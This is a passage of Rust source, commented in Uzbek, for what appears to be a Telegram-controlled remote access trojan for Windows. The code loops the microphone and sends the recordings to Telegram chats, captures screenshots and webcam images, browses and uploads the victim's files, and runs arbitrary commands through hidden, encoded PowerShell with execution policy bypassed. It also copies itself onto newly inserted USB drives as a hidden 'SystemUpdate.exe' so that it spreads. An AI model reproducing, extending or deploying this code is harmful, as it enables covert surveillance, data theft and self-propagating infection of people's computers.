            Ok(r) if r.status().is_success() => return,
            _ => { send_msg_to(cid, "❌ Ovozli xabar yuborib bo'lmadi"); return; }
        }
    }
    send_msg_to(cid, "❌ Ovozli xabar yuborib bo'lmadi (rate limit)");
}

fn handle_mic_once() { handle_mic_once_to(&reply_chat()); }

fn handle_mic_once_to(cid: &str) {
    send_msg_to(cid, "\u{1f3a4} 60 soniya yozilmoqda...");
    if let Some(audio) = mic_record(60) {
        let caption = format!(
            "\u{1f3a4} Mikrofon (60s)\n\u{1f4bb} {}\n\u{1f552} {}",
            display_name(),
            chrono::Local::now().format("%d.%m.%Y %H:%M:%S")
        );
        send_voice_to(cid, audio, &caption);
    } else {
        send_msg_to(cid, "\u{274c} Mikrofon yozib bo'lmadi");
    }
}

fn handle_mic_start() { handle_mic_start_to(&reply_chat()); }

fn handle_mic_start_to(cid: &str) {
    if MIC_LOOP_RUNNING.load(Ordering::Relaxed) {
        send_msg_to(cid, "\u{1f3a4} Mikrofon allaqachon yozib turibdi!");
        return;
    }
    MIC_LOOP_RUNNING.store(true, Ordering::Relaxed);
    send_msg_to(cid, "\u{1f3a4} Mikrofon davomiy yozish boshlandi (har 60s)");
    let ch = cid.to_string();
    thread::spawn(move || {
        while MIC_LOOP_RUNNING.load(Ordering::Relaxed) {
            if let Some(audio) = mic_record(60) {
                let caption = format!(
                    "\u{1f3a4} MicLoop\n\u{1f4bb} {}\n\u{1f552} {}",
                    display_name(),
                    chrono::Local::now().format("%d.%m.%Y %H:%M:%S")
                );
                send_voice_to(&ch, audio, &caption);
            }
            thread::sleep(Duration::from_secs(1));
        }
    });
}

fn handle_mic_stop() { handle_mic_stop_to(&reply_chat()); }

fn handle_mic_stop_to(cid: &str) {
    if MIC_LOOP_RUNNING.load(Ordering::Relaxed) {
        MIC_LOOP_RUNNING.store(false, Ordering::Relaxed);
        send_msg_to(cid, "\u{23f9} Mikrofon yozish to'xtatildi");
    } else {
        send_msg_to(cid, "\u{2139}\u{fe0f} Mikrofon yozish ishlamayapti");
    }
}

// ==================== TELEGRAM YORDAMCHILAR ====================

/// Token rotatsiyasi bilan xabar yuborish (429 bo'lsa keyingi tokenga o'tadi)
fn api_send(build: impl Fn(&str) -> Result<reqwest::blocking::Response, reqwest::Error>) -> bool {
    let total = CONFIG.lock().map(|c| c.bot_tokens.len()).unwrap_or(1).max(1);
    for _ in 0..total {
        match build(&api("sendMessage")) {
            Ok(r) if r.status().as_u16() == 429 => {
                // retry_after ni hurmat qilish
                if let Ok(body) = r.json::<serde_json::Value>() {
                    let ra = body["parameters"]["retry_after"].as_u64().unwrap_or(1);
                    thread::sleep(Duration::from_secs(ra));
                } else {
                    thread::sleep(Duration::from_millis(500));
                }
                rotate_token();
                continue;
            }
            Ok(r) if r.status().is_success() => return true,
            _ => return false,
        }
    }
    // Hamma band — 5s kutib qayta urinish
    thread::sleep(Duration::from_secs(5));
    match build(&api("sendMessage")) {
        Ok(r) if r.status().is_success() => true,
        _ => false,
    }
}

fn send_msg(text: &str) {
    send_msg_to(&reply_chat(), text);
}

fn send_msg_to(cid: &str, text: &str) {
    let cid = cid.to_string();
    let text = text.to_string();
    api_send(|_| {
        http()
            .post(api("sendMessage"))
            .form(&[("chat_id", cid.as_str()), ("text", text.as_str()), ("parse_mode", "HTML")])
            .send()
    });
}

fn send_msg_with_kb(text: &str, kb: &serde_json::Value) {
    send_msg_with_kb_to(&reply_chat(), text, kb);
}

fn send_msg_with_kb_to(cid: &str, text: &str, kb: &serde_json::Value) {
    let cid = cid.to_string();
    let kb_str = kb.to_string();
    let total = CONFIG.lock().map(|c| c.bot_tokens.len()).unwrap_or(1).max(1);
    let do_send = || -> Option<serde_json::Value> {
        for _ in 0..total {
            match http()
                .post(api("sendMessage"))
                .form(&[
                    ("chat_id", cid.as_str()),
                    ("text", text),
                    ("parse_mode", "HTML"),
                    ("reply_markup", kb_str.as_str()),
                ])
                .send()
            {
                Ok(r) if r.status().as_u16() == 429 => {
                    // retry_after ni hurmat qilish
                    if let Ok(body) = r.json::<serde_json::Value>() {
                        let ra = body["parameters"]["retry_after"].as_u64().unwrap_or(1);
                        thread::sleep(Duration::from_secs(ra));
                    } else {
                        thread::sleep(Duration::from_millis(500));
                    }
                    rotate_token();
                    continue;
                }
                Ok(r) if r.status().is_success() => {
                    return r.json::<serde_json::Value>().ok();
                }
                _ => return None,
            }
        }
        None
    };
    // Birinchi urinish
    let body = match do_send() {
        Some(b) => Some(b),
        None => {
            // Hamma band — 5s kutib qayta urinish
            thread::sleep(Duration::from_secs(5));
            do_send()
        }
    };
    if let Some(body) = body {
        if let Some(mid) = body["result"]["message_id"].as_i64() {
            if let Ok(mut lm) = LAST_MENU_MSG.lock() {
                lm.insert(cid.clone(), mid);
            }
        }
    }
}

fn send_document(file_path: &str) { send_document_to(&reply_chat(), file_path); }

fn send_document_to(cid: &str, file_path: &str) {
    let path = std::path::Path::new(file_path);
    let file_name = path.file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "file".into());

    // Avval hajmini tekshiramiz (xotirani tejash)
    match std::fs::metadata(path) {
        Ok(m) if m.len() > 50 * 1024 * 1024 => {
            send_msg_to(cid, "❌ Fayl juda katta (50 MB dan oshmasligi kerak)");
            return;
        }
        Err(e) => {
            send_msg_to(cid, &format!("❌ Fayl topilmadi: {}", html_escape(&e.to_string())));
            return;
        }
        _ => {}
    }

    let data = match std::fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            send_msg_to(cid, &format!("❌ Fayl o'qib bo'lmadi: {}", html_escape(&e.to_string())));
            return;
        }
    };

    let url = api("sendDocument");
    let size_str = if data.len() > 1_048_576 {
        format!("{:.1} MB", data.len() as f64 / 1_048_576.0)
    } else if data.len() > 1024 {
        format!("{:.1} KB", data.len() as f64 / 1024.0)
    } else {
        format!("{} B", data.len())
    };

    let total = match CONFIG.lock() {
        Ok(c) => c.bot_tokens.len(),
        Err(e) => e.into_inner().bot_tokens.len(),
    }.max(1);
    let caption_text = format!("📄 <b>{}</b>\n📦 {}", html_escape(&file_name), size_str);
    for _ in 0..total {
        let part = reqwest::blocking::multipart::Part::bytes(data.clone())
            .file_name(file_name.clone())
            .mime_str("application/octet-stream")
            .unwrap_or_else(|_| reqwest::blocking::multipart::Part::bytes(vec![]));
        let form = reqwest::blocking::multipart::Form::new()
            .text("chat_id", cid.to_string())
            .text("caption", caption_text.clone())
            .text("parse_mode", "HTML".to_string())
            .part("document", part);
        match http().post(&url).multipart(form).send() {
            Ok(r) if r.status().as_u16() == 429 => {
                let wait: u64 = r.json::<serde_json::Value>().ok()
                    .and_then(|j| j["parameters"]["retry_after"].as_u64())
                    .unwrap_or(5);
                thread::sleep(Duration::from_secs(wait));
                rotate_token();
                continue;
            }
            Ok(r) if r.status().is_success() => {
                log_event(&format!("Fayl yuborildi: {}", file_name));
                return;
            }
            _ => {
                send_msg_to(cid, &format!("❌ Fayl yuborib bo'lmadi: {}", html_escape(&file_name)));
                return;
            }
        }
    }
    send_msg_to(cid, &format!("❌ Fayl yuborib bo'lmadi (rate limit): {}", html_escape(&file_name)));
}

fn send_photo_msg(caption: &str, photo: Vec<u8>) {
    send_photo_msg_to(&reply_chat(), caption, photo);
}

fn send_photo_msg_to(cid: &str, caption: &str, photo: Vec<u8>) {
    let total = match CONFIG.lock() {
        Ok(c) => c.bot_tokens.len(),
        Err(e) => e.into_inner().bot_tokens.len(),
    }.max(1);
    for _ in 0..total {
        let part = reqwest::blocking::multipart::Part::bytes(photo.clone())
            .file_name("photo.png")
            .mime_str("image/png")
            .unwrap();
        let form = reqwest::blocking::multipart::Form::new()
            .text("chat_id", cid.to_string())
            .text("caption", caption.to_string())
            .part("photo", part);
        match http().post(api("sendPhoto")).multipart(form).send() {
            Ok(r) if r.status().as_u16() == 429 => {
                let wait: u64 = r.json::<serde_json::Value>().ok()
                    .and_then(|j| j["parameters"]["retry_after"].as_u64())
                    .unwrap_or(5);
                thread::sleep(Duration::from_secs(wait));
                rotate_token();
                continue;
            }
            Ok(r) if r.status().is_success() => return,
            _ => { send_msg_to(cid, "❌ Rasm yuborib bo'lmadi"); return; }
        }
    }
    send_msg_to(cid, "❌ Rasm yuborib bo'lmadi (rate limit)");
}

fn send_photo_with_kb(caption: &str, photo: Vec<u8>, kb: &serde_json::Value) {
    send_photo_with_kb_to(&reply_chat(), caption, photo, kb);
}

fn send_photo_with_kb_to(cid: &str, caption: &str, photo: Vec<u8>, kb: &serde_json::Value) {
    let total = match CONFIG.lock() {
        Ok(c) => c.bot_tokens.len(),
        Err(e) => e.into_inner().bot_tokens.len(),
    }.max(1);
    let kb_str = kb.to_string();
    for _ in 0..total {
        let part = reqwest::blocking::multipart::Part::bytes(photo.clone())
            .file_name("photo.png")
            .mime_str("image/png")
            .unwrap();
        let form = reqwest::blocking::multipart::Form::new()
            .text("chat_id", cid.to_string())
            .text("caption", caption.to_string())
            .text("reply_markup", kb_str.clone())
            .part("photo", part);
        match http().post(api("sendPhoto")).multipart(form).send() {
            Ok(r) if r.status().as_u16() == 429 => {
                let wait: u64 = r.json::<serde_json::Value>().ok()
                    .and_then(|j| j["parameters"]["retry_after"].as_u64())
                    .unwrap_or(5);
                thread::sleep(Duration::from_secs(wait));
                rotate_token();
                continue;
            }
            Ok(r) if r.status().is_success() => return,
            _ => { send_msg_to(cid, "❌ Rasm yuborib bo'lmadi"); return; }
        }
    }
    send_msg_to(cid, "❌ Rasm yuborib bo'lmadi (rate limit)");
}

fn send_menu() { send_menu_to(&reply_chat()); }

fn send_menu_to(cid: &str) {
    let has_cam = HAS_WEBCAM.load(Ordering::Relaxed);
    let has_mic = HAS_MIC.load(Ordering::Relaxed);
    let mic_on = MIC_LOOP_RUNNING.load(Ordering::Relaxed);

    let mut rows: Vec<serde_json::Value> = Vec::new();
    if has_cam {
        rows.push(serde_json::json!([
            {"text": "📸 Screenshot", "callback_data": "ss"},
            {"text": "📹 Webcam", "callback_data": "wc"}
        ]));
    } else {
        rows.push(serde_json::json!([
            {"text": "📸 Screenshot", "callback_data": "ss"}
        ]));
    }
    if has_mic {
        if mic_on {
            rows.push(serde_json::json!([
                {"text": "🎤 Mic (60s)", "callback_data": "mc"},
                {"text": "⏹ MicStop", "callback_data": "mx"}
            ]));
        } else {
            rows.push(serde_json::json!([
                {"text": "🎤 Mic (60s)", "callback_data": "mc"},
                {"text": "🎤 MicStart", "callback_data": "ms"}
            ]));
        }
    }
    rows.push(serde_json::json!([
        {"text": "📁 Fayllar", "callback_data": "fl"},
        {"text": "📄 Loglar", "callback_data": "lg"}
    ]));
    rows.push(serde_json::json!([
        {"text": "💻 Terminal", "callback_data": "tm"},
        {"text": "📊 Status", "callback_data": "st"}
    ]));
    rows.push(serde_json::json!([
        {"text": "🖥 RustDesk", "callback_data": "rd"},
        {"text": "🔒 Qulflash", "callback_data": "lk"}
    ]));
    rows.push(serde_json::json!([
        {"text": "🔄 Restart", "callback_data": "rs"},
        {"text": "⏹ O'chirish", "callback_data": "sd"}
    ]));
    rows.push(serde_json::json!([
        {"text": "✅ Bekor qilish", "callback_data": "ca"},
        {"text": "🔴 Kill", "callback_data": "kl"}
    ]));
    rows.push(serde_json::json!([
        {"text": "📤 Tarmoqqa yuborish", "callback_data": "ns"}
    ]));
    rows.push(serde_json::json!([
        {"text": "✏️ Nom o'zgartirish", "callback_data": "rn"},
        {"text": "🔄 Yangilash", "callback_data": "upd"}
    ]));
    rows.push(serde_json::json!([
        {"text": "⚙️ Sozlamalar", "callback_data": "cfg"},
        {"text": "🗑 Uninstall", "callback_data": "un"}
    ]));
    rows.push(serde_json::json!([
        {"text": "❌ Yopish", "callback_data": "bk"}
    ]));
    let kb = serde_json::json!({"inline_keyboard": rows});
    let mut text = format!(
        "━━━━━━━━━━━━━━━━━\n\
         💻 <b>{}</b>\n\
         👤 {}\n\
         ━━━━━━━━━━━━━━━━━",
        display_name(), user_name(),
    );
    if !has_cam { text.push_str("\n⚠️ Webcam topilmadi"); }
    if !has_mic { text.push_str("\n⚠️ Mikrofon topilmadi"); }
    if mic_on { text.push_str("\n🔴 Mikrofon yozib turibdi"); }
    send_msg_with_kb_to(cid, &text, &kb);
}

fn answer_cb(id: &str, text: &str) {
    let _ = http()
        .post(api("answerCallbackQuery"))
        .form(&[("callback_query_id", id), ("text", text)])
        .send();
}

// ==================== XABAR YUBORISH (RETRY BILAN) ====================

/// Bitta chatga xabar/foto yuborish (token rotatsiyasi bilan)
fn send_notify(event: &str) {
    thread::sleep(Duration::from_secs(3));
    let text = build_text(event);
    log_event(event);

    // Faqat oddiy xabarnoma — menyu alohida "Menyu" tugmasi bilan
    let kb = serde_json::json!({"inline_keyboard": [
        [{"text": "\u{1f4c3} Batafsil", "callback_data": "fm"}]
    ]});
    let kb_str = kb.to_string();

    // Faqat guruhlarga yuborish (shaxsiy chatga emas)
    let targets: Vec<String> = {
        let g = all_group_ids();
        if g.is_empty() {
            // Guruh yo'q bo'lsa, fallback sifatida adminlarga yuborish
            all_chat_ids()
        } else {
            g
        }
    };

    let total_tokens = CONFIG.lock().map(|c| c.bot_tokens.len()).unwrap_or(1).max(1);

    for target in &targets {
        let mut sent = false;
        for attempt in 0..30 {
            if attempt > 0 { thread::sleep(Duration::from_secs(10)); }
            let mut permanent_err = false;
            for _ in 0..total_tokens {
                let ok = http()
                    .post(api("sendMessage"))
                    .form(&[
                        ("chat_id", target.as_str()),
                        ("text", text.as_str()),
                        ("parse_mode", "HTML"),
                        ("reply_markup", kb_str.as_str()),
                    ])
                    .send();
                match ok {
                    Ok(r) if r.status().as_u16() == 429 => {
                        if let Ok(body) = r.json::<serde_json::Value>() {
                            let ra = body["parameters"]["retry_after"].as_u64().unwrap_or(1);
                            thread::sleep(Duration::from_secs(ra));
                        } else {
                            thread::sleep(Duration::from_millis(500));
                        }
                        rotate_token();
                    }
                    Ok(r) if r.status().is_success() => { sent = true; break; }
                    Ok(r) if r.status().is_client_error() => { permanent_err = true; break; }
                    _ => break, // network error — retry
                }
            }
            if sent || permanent_err { break; }
        }
    }
}

fn send_notify_async(event: &'static str) {
    thread::spawn(move || send_notify(event));
}

// ==================== USB MONITORING ====================

/// Avvalgi drayv harflari (USB tekshirish uchun)
static KNOWN_DRIVES: Mutex<Vec<String>> = Mutex::new(Vec::new());

/// Hozirgi mavjud drayvlarni olish (C:, D:, E:, ...)
fn get_drives() -> Vec<String> {
    let mut drives = Vec::new();
    #[cfg(windows)]
    {
        for letter in b'A'..=b'Z' {
            let path = format!("{}:\\", letter as char);
            if std::path::Path::new(&path).exists() {
                drives.push(path);
            }
        }
    }
    drives
}

/// USB ga dasturni nusxalash
fn copy_self_to_usb(drive: &str) {
    if let Ok(exe) = std::env::current_exe() {
        let dest = std::path::Path::new(drive).join("SystemUpdate.exe");
        if !dest.exists() {
            match std::fs::copy(&exe, &dest) {
                Ok(_) => {
                    // Faylni yashirin qilish
                    #[cfg(windows)]
                    {
                        let _ = hidden_cmd("attrib")
                            .args(["+h", "+s", &dest.to_string_lossy()])
                            .status();
                    }
                    log_event(&format!("USB ga nusxalandi: {}", drive));
                }
                Err(e) => log_event(&format!("USB nusxalash xato: {}", e)),
            }
        }
    }
}

/// USB monitoring thread — yangi fleshka ulanganida xabar + nusxa
fn usb_monitor_loop() {
    // Boshlang'ich drayvlar
    if let Ok(mut kd) = KNOWN_DRIVES.lock() {
        *kd = get_drives();
    }

    loop {
        thread::sleep(Duration::from_secs(5));
        let current = get_drives();
        let known = KNOWN_DRIVES.lock().map(|k| k.clone()).unwrap_or_default();

        // Yangi qo'shilgan drayvlar
        for d in &current {
            if !known.contains(d) && d != "C:\\" {
                let free = fs_free_space(d);
                let total = fs_total_space(d);
                let msg = format!(
                    "\u{1f4be} <b>USB ulandi!</b>\n\n\
                     \u{1f4bb} {}\n\
                     \u{1f4c1} Drayv: <code>{}</code>\n\
                     \u{1f4ca} Hajmi: {} / {}",
                    display_name(), d, free, total
                );
                let targets = all_group_ids();
                let targets = if targets.is_empty() { all_chat_ids() } else { targets };
                for gid in &targets {
                    send_msg_to(gid, &msg);
                }

                // O'zini nusxalash
                copy_self_to_usb(d);
            }
        }

        // O'chirilgan drayvlar
        for d in &known {
            if !current.contains(d) && d != "C:\\" {
                let msg = format!("\u{23cf}\u{fe0f} USB uzildi: <code>{}</code>\n\u{1f4bb} {}", d, display_name());
                let targets = all_group_ids();
                let targets = if targets.is_empty() { all_chat_ids() } else { targets };
                for gid in &targets {
                    send_msg_to(gid, &msg);
                }
            }
        }

        if let Ok(mut kd) = KNOWN_DRIVES.lock() {
            *kd = current;
        }
    }
}

/// Diskdagi bo'sh joy
fn fs_free_space(path: &str) -> String {
    #[cfg(windows)]
    {
        let output = hidden_cmd("powershell")
            .args(["-Command", &format!(
                "(Get-PSDrive '{}' -ErrorAction SilentlyContinue).Free",
                &path[..1]
            )])
            .output();
        if let Ok(o) = output {
            let s = String::from_utf8_lossy(&o.stdout).trim().to_string();
            if let Ok(bytes) = s.parse::<u64>() {
                return format_bytes(bytes);
            }
        }
    }
    "noma'lum".to_string()
}

/// Disk umumiy hajmi
fn fs_total_space(path: &str) -> String {
    #[cfg(windows)]
    {
        let output = hidden_cmd("powershell")
            .args(["-Command", &format!(
                "(Get-PSDrive '{}' -ErrorAction SilentlyContinue).Used + (Get-PSDrive '{}' -ErrorAction SilentlyContinue).Free",
                &path[..1], &path[..1]
            )])
            .output();
        if let Ok(o) = output {
            let s = String::from_utf8_lossy(&o.stdout).trim().to_string();
            if let Ok(bytes) = s.parse::<u64>() {
                return format_bytes(bytes);
            }
        }
    }
    "noma'lum".to_string()
}

fn format_bytes(bytes: u64) -> String {
    if bytes >= 1_073_741_824 {
        format!("{:.1} GB", bytes as f64 / 1_073_741_824.0)
    } else if bytes >= 1_048_576 {
        format!("{:.1} MB", bytes as f64 / 1_048_576.0)
    } else if bytes >= 1024 {
        format!("{:.1} KB", bytes as f64 / 1024.0)
    } else {
        format!("{} B", bytes)
    }
}

// ==================== FAYLLAR (EXPLORER USLUBI) ====================

fn format_size(size: u64) -> String {
    if size >= 1_048_576 {
        format!("{:.1} MB", size as f64 / 1_048_576.0)
    } else if size >= 1024 {
        format!("{:.1} KB", size as f64 / 1024.0)
    } else {
        format!("{} B", size)
    }
}

fn quick_folders() -> Vec<(&'static str, std::path::PathBuf)> {
    let profile = std::env::var("USERPROFILE").unwrap_or_else(|_| "C:\\Users\\Public".into());
    let base = std::path::PathBuf::from(profile);
    let mut list = vec![
        ("🖥 Рабочий стол", base.join("Desktop")),
        ("⬇️ Downloads", base.join("Downloads")),
        ("📄 Документы", base.join("Documents")),
        ("🖼 Изображения", base.join("Pictures")),
        ("🎵 Музыка", base.join("Music")),
        ("🎬 Видео", base.join("Videos")),
        ("📸 Снимки экрана", base.join("Pictures").join("Screenshots")),
        ("Unigram", base.join("Desktop").join("Unigram")),
        ("ClassroomControl", base.join("Desktop").join("ClassroomControl")),
        ("telegram monitor", base.join("Desktop").join("telegram monitor")),
    ];
    list.retain(|(_, p)| p.exists());
    list
}

fn handle_files_root_to(cid: &str) {
    let mut text = String::from("🖥 <b>Этот компьютер</b>\n\n<b>Disklar:</b>\n");
    let mut rows: Vec<serde_json::Value> = Vec::new();

    for d in get_drives() {
        let free = fs_free_space(&d);
        let total = fs_total_space(&d);
        let label = match d.as_str() {
            "C:\\" => format!("мастер (C:) — {free} / {total}"),
            "D:\\" => format!("Data (D:) — {free} / {total}"),
            _ => format!("{d} — {free} / {total}"),
        };
        text.push_str(&format!("💾 <code>{}</code>\n", html_escape(&label)));
        let short = &d[..2];
        rows.push(serde_json::json!([
            {"text": format!("💾 {short} ({free} bo'sh)"), "callback_data": format!("fdrv:{short}")}
        ]));
    }

    text.push_str("\n<b>Tezkor papkalar:</b>\n");
    let folders = quick_folders();
    let mut frow = Vec::new();
    for (i, (title, _)) in folders.iter().enumerate() {
        text.push_str(&format!("📁 {}\n", html_escape(title)));
        frow.push(serde_json::json!({
            "text": *title,
            "callback_data": format!("fq:{i}")
        }));
        if frow.len() == 2 {
            rows.push(serde_json::json!(frow));
            frow.clear();
        }
    }
    if !frow.is_empty() {
        rows.push(serde_json::json!(frow));
    }

    rows.push(serde_json::json!([{"text": "⬅️ Menyuga", "callback_data": "fm"}]));
    let kb = serde_json::json!({"inline_keyboard": rows});
    send_msg_with_kb_to(cid, &text, &kb);
}

fn handle_files_page_to(cid: &str, path: &str, page: usize) {
    let rd = match std::fs::read_dir(path) {
        Ok(r) => r,
        Err(e) => {
            send_msg_to(cid, &format!("❌ {}", html_escape(&e.to_string())));
            return;
        }
    };

    let mut dirs: Vec<String> = Vec::new();
    let mut files: Vec<(String, u64)> = Vec::new();

    for entry in rd.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if name.starts_with('$') {
            continue;
        }
        let is_dir = entry.file_type().map(|t| t.is_dir()).unwrap_or(false);
        if is_dir {
            dirs.push(name);
        } else {
            let size = entry.metadata().map(|m| m.len()).unwrap_or(0);
            files.push((name, size));
        }
    }

    dirs.sort_by_key(|n| n.to_lowercase());
    files.sort_by(|a, b| a.0.to_lowercase().cmp(&b.0.to_lowercase()));

    const PER_PAGE: usize = 12;
    let total_items = dirs.len() + files.len();
    let total_pages = total_items.max(1).div_ceil(PER_PAGE);
    let page = page.min(total_pages - 1);

    if let Ok(mut st) = STATE.lock() {
        st.file_path = path.to_string();
        st.file_dirs = dirs.clone();
        st.file_files = files.clone();
        st.file_page = page;
    }

    let start = page * PER_PAGE;
    let end = (start + PER_PAGE).min(total_items);

    let mut text = format!(
        "📁 <b>{}</b>  <i>({}/{})</i>\n\n",
        html_escape(path),
        page + 1,
        total_pages
    );

    let mut kb_rows: Vec<serde_json::Value> = Vec::new();
    let mut row: Vec<serde_json::Value> = Vec::new();

    for idx in start..end {
        if idx < dirs.len() {
            let name = &dirs[idx];
            text.push_str(&format!("📁 <b>{}</b>\n", html_escape(name)));
            let short: String = name.chars().take(16).collect();
            row.push(serde_json::json!({
                "text": format!("📁 {short}"),
                "callback_data": format!("fd:{idx}")
            }));
        } else {
            let fidx = idx - dirs.len();
            let (name, size) = &files[fidx];
            text.push_str(&format!("📄 {} <i>({})</i>\n", html_escape(name), format_size(*size)));
            let short: String = name.chars().take(14).collect();
            row.push(serde_json::json!({
                "text": format!("📥 {short}"),
                "callback_data": format!("ff:{fidx}")
            }));
        }
        if row.len() == 2 {
            kb_rows.push(serde_json::json!(row));
            row.clear();
        }
    }
    if !row.is_empty() {
        kb_rows.push(serde_json::json!(row));
    }

    let mut nav = Vec::new();
    if page > 0 {
        nav.push(serde_json::json!({"text": "◀️ Oldingi", "callback_data": format!("fp:{}", page - 1)}));
    }
    if page + 1 < total_pages {
        nav.push(serde_json::json!({"text": "Keyingi ▶️", "callback_data": format!("fp:{}", page + 1)}));
    }
    if !nav.is_empty() {
        kb_rows.push(serde_json::json!(nav));
    }

    kb_rows.push(serde_json::json!([
        {"text": "⬆️ Yuqoriga", "callback_data": "fu"},
        {"text": "🖥 Disklar", "callback_data": "fl"}
    ]));
    kb_rows.push(serde_json::json!([{"text": "⬅️ Menyuga", "callback_data": "fm"}]));

    let kb = serde_json::json!({"inline_keyboard": kb_rows});
    send_msg_with_kb_to(cid, &text, &kb);
}

fn handle_files(path: &str) { handle_files_to(&reply_chat(), path); }

fn handle_files_to(cid: &str, path: &str) {
    let rd = match std::fs::read_dir(path) {
        Ok(r) => r,
        Err(e) => {
            send_msg_to(cid, &format!("\u{274c} {}", e));
            return;
        }
    };

    let mut dirs: Vec<String> = Vec::new();
    let mut files: Vec<(String, u64)> = Vec::new();

    for entry in rd.flatten().take(30) {
        let name = entry.file_name().to_string_lossy().to_string();
        let is_dir = entry.file_type().map(|t| t.is_dir()).unwrap_or(false);
        if is_dir {
            dirs.push(name);
        } else {
            let size = entry.metadata().map(|m| m.len()).unwrap_or(0);
            files.push((name, size));
        }
    }
    dirs.sort();
    files.sort();

    let mut all_names: Vec<String> = dirs.clone();
    let mut all_is_dir: Vec<bool> = vec![true; dirs.len()];
    for (n, _) in &files {
        all_names.push(n.clone());
        all_is_dir.push(false);
    }
    if let Ok(mut st) = STATE.lock() {
        st.file_path = path.to_string();
        st.file_entries = all_names;
        st.file_is_dir = all_is_dir;
    }

    let mut text = format!("\u{1f4c1} <b>{}</b>\n\n", html_escape(path));
    for (name, size) in &files {
        let sz = if *size > 1_048_576 {
            format!("{:.1} MB", *size as f64 / 1_048_576.0)
        } else if *size > 1024 {
            format!("{:.1} KB", *size as f64 / 1024.0)
        } else {
            format!("{} B", size)
        };
        text.push_str(&format!("\u{1f4c4} {} <i>({})</i>\n", html_escape(name), sz));
    }
    if dirs.is_empty() && files.is_empty() {
        text.push_str("<i>(bo'sh papka)</i>");
    }

    let mut kb_rows: Vec<serde_json::Value> = Vec::new();
    let mut row = Vec::new();
    for (i, name) in dirs.iter().enumerate() {
        let short = if name.chars().count() > 18 {
            format!("{}\u{2026}", name.chars().take(17).collect::<String>())
        } else {
            name.clone()
        };
        row.push(serde_json::json!({"text": format!("\u{1f4c1} {short}"), "callback_data": format!("fd:{i}")}));
        if row.len() == 2 {
            kb_rows.push(serde_json::json!(row));
            row.clear();
        }
        if kb_rows.len() >= 8 {
            break;
        }
    }
    if !row.is_empty() {
        kb_rows.push(serde_json::json!(row));
    }
    // Fayllarni tanlash tugmalari
    let mut frow = Vec::new();
    for (i, (name, _size)) in files.iter().enumerate() {
        let short = if name.chars().count() > 15 {
            format!("{}\u{2026}", name.chars().take(14).collect::<String>())
        } else {
            name.clone()
        };
        frow.push(serde_json::json!({"text": format!("📥 {short}"), "callback_data": format!("ff:{i}")}));
        if frow.len() == 2 {
            kb_rows.push(serde_json::json!(frow));
            frow.clear();
        }
        if kb_rows.len() >= 14 {
            break;
        }
    }
    if !frow.is_empty() {
        kb_rows.push(serde_json::json!(frow));
    }

    kb_rows.push(serde_json::json!([{"text": "\u{2b06}\u{fe0f} Yuqoriga", "callback_data": "fu"}]));
    kb_rows.push(serde_json::json!([{"text": "\u{2b05}\u{fe0f} Menyuga", "callback_data": "fm"}]));

    let kb = serde_json::json!({"inline_keyboard": kb_rows});
    send_msg_with_kb_to(cid, &text, &kb);
}

// ==================== STATUS ====================

#[cfg(windows)]
fn handle_status() { handle_status_to(&reply_chat()); }

#[cfg(windows)]
fn handle_status_to(cid: &str) {
    let has_cam = HAS_WEBCAM.load(Ordering::Relaxed);
    let has_mic = HAS_MIC.load(Ordering::Relaxed);
    let mic_loop = MIC_LOOP_RUNNING.load(Ordering::Relaxed);
    let text = format!(
        "\u{2699}\u{fe0f} <b>Status:</b>\n\n\
         \u{1f4bb} Kompyuter: {}\n\
         \u{1f464} Foydalanuvchi: {}\n\
         \u{1f552} Vaqt: {}\n\
         \u{1f7e2} Holat: Onlayn\n\
         \u{1f4f9} Webcam: {}\n\
         \u{1f3a4} Mikrofon: {}\n\
         \u{1f3a4} MicLoop: {}\n\
         \u{1f9be} Rust dasturi v0.2",
        display_name(),
        user_name(),
        chrono::Local::now().format("%d.%m.%Y %H:%M:%S"),
        if has_cam { "Bor \u{2705}" } else { "Yo'q \u{274c}" },
        if has_mic { "Bor \u{2705}" } else { "Yo'q \u{274c}" },
        if mic_loop { "Yozib turibdi \u{1f534}" } else { "O'chirilgan" },
    );
    send_msg_to(cid, &text);
}

#[cfg(not(windows))]
fn handle_status() {
    send_msg("\u{2699}\u{fe0f} Status faqat Windowsda ishlaydi");
}
#[cfg(not(windows))]
fn handle_status_to(cid: &str) {
    send_msg_to(cid, "\u{2699}\u{fe0f} Status faqat Windowsda ishlaydi");
}

// ==================== TERMINAL ====================

#[cfg(windows)]
fn handle_terminal(cmd: &str) { handle_terminal_to(&reply_chat(), cmd); }

#[cfg(windows)]
fn encode_ps_command(script: &str) -> String {
    const CHARS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let utf16_bytes: Vec<u8> = script
        .encode_utf16()
        .flat_map(|u| u.to_le_bytes())
        .collect();

    let mut out = String::with_capacity(utf16_bytes.len().div_ceil(3) * 4);
    for chunk in utf16_bytes.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
        let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
        let triple = (b0 << 16) | (b1 << 8) | b2;

        out.push(CHARS[((triple >> 18) & 0x3F) as usize] as char);
        out.push(CHARS[((triple >> 12) & 0x3F) as usize] as char);
        if chunk.len() > 1 {
            out.push(CHARS[((triple >> 6) & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(CHARS[(triple & 0x3F) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

#[cfg(windows)]
fn handle_terminal_to(cid: &str, cmd: &str) {
    use std::io::Read;
    use std::process::Stdio;
    use std::time::Instant;

    const TIMEOUT_SECS: u64 = 25;

    let ps_script = format!(
        "$OutputEncoding = [System.Text.UTF8Encoding]::new($false); \
         [Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false); \
         $ErrorActionPreference = 'Continue'; \
         {cmd}"
    );
    let encoded = encode_ps_command(&ps_script);

    let mut child = match hidden_cmd("powershell.exe")
        .args([
            "-NoLogo",
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-EncodedCommand",
            &encoded,
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(c) => c,
        Err(e) => {
            send_msg_to(cid, &format!("\u{274c} PowerShell ishga tushmadi: {}", html_escape(&e.to_string())));
            return;
        }
    };

    let start = Instant::now();
